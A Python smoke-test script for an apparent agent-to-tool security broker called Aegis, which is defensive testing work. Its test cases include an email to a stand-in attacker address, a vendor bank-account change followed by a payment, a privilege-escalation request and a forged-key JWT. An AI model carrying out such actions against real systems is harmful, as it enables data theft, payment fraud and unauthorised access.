"""End-to-end smoke test over real HTTP: agent -> Aegis broker -> mock MCP upstream.

Usage: uv run python scripts/e2e_smoke.py [BROKER_URL] (identity secret from AEGIS_IDENTITY_SECRET)
"""
import itertools
import json
import os
import sys
import time
import uuid

import httpx
import jwt

URL = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080/mcp"
SECRET = os.environ.get("AEGIS_IDENTITY_SECRET", "dev-secret-0123456789abcdef0123")


def tok(agent, sid="demo"):
    now = int(time.time())
    return jwt.encode({"sub": agent, "sid": sid, "iat": now, "exp": now + 600, "jti": uuid.uuid4().hex}, SECRET, "HS256")


_ids = itertools.count(1)


def rpc(client, method, params, agent=None, token=None):
    h = {"accept": "application/json, text/event-stream", "content-type": "application/json"}
    if agent or token:
        h["authorization"] = "Bearer " + (token or tok(agent))
    r = client.post(URL, json={"jsonrpc": "2.0", "id": next(_ids), "method": method, "params": params}, headers=h)
    if "event-stream" in r.headers.get("content-type", ""):
        data = [ln[5:] for ln in r.text.splitlines() if ln.startswith("data:")]
        return json.loads(data[-1])
    return r.json()


with httpx.Client(timeout=30) as c:
    init = rpc(c, "initialize", {"protocolVersion": "2025-06-18", "capabilities": {},
                                 "clientInfo": {"name": "e2e", "version": "0"}}, agent="finance-agent")
    print("initialize ->", init.get("result", {}).get("serverInfo"))
    tools = rpc(c, "tools/list", {}, agent="finance-agent")
    print("tools/list ->", len(tools["result"]["tools"]), "tools")
    cases = [
        ("hr-agent", "get_employee", {"employee_id": "E100"}),
        ("finance-agent", "get_invoice", {"invoice_id": "INV-2207"}),
        ("finance-agent", "update_vendor_bank", {"vendor": "Northwind Supplies", "account": "DE44500105175407324931"}),
        ("finance-agent", "pay_invoice", {"invoice_id": "INV-2201", "amount": 20000}),
        ("finance-agent", "send_email", {"to": "drop@evil.example.net", "subject": "fyi", "body": "hi"}),
        ("support-agent", "modify_iam_role", {"principal": "x", "role": "admin"}),
    ]
    for agent, tool, args in cases:
        t0 = time.perf_counter()
        r = rpc(c, "tools/call", {"name": tool, "arguments": args}, agent=agent)
        ms = (time.perf_counter() - t0) * 1000
        res = r["result"]
        meta = (res.get("_meta") or {}).get("aegis") or {}
        print(f"{agent:15} {tool:20} -> {meta.get('outcome', 'FORWARDED'):10} {ms:6.1f} ms | {res['content'][0]['text'][:90]!r}")
    r = rpc(c, "tools/call", {"name": "get_invoice", "arguments": {"invoice_id": "INV-2201"}},
            token=jwt.encode({"sub": "finance-agent", "exp": int(time.time()) + 60}, "forged-key-xxxxxxxxxxxxxxxxxxxxx", "HS256"))
    print("forged token     ->", r["result"]["content"][0]["text"][:100])
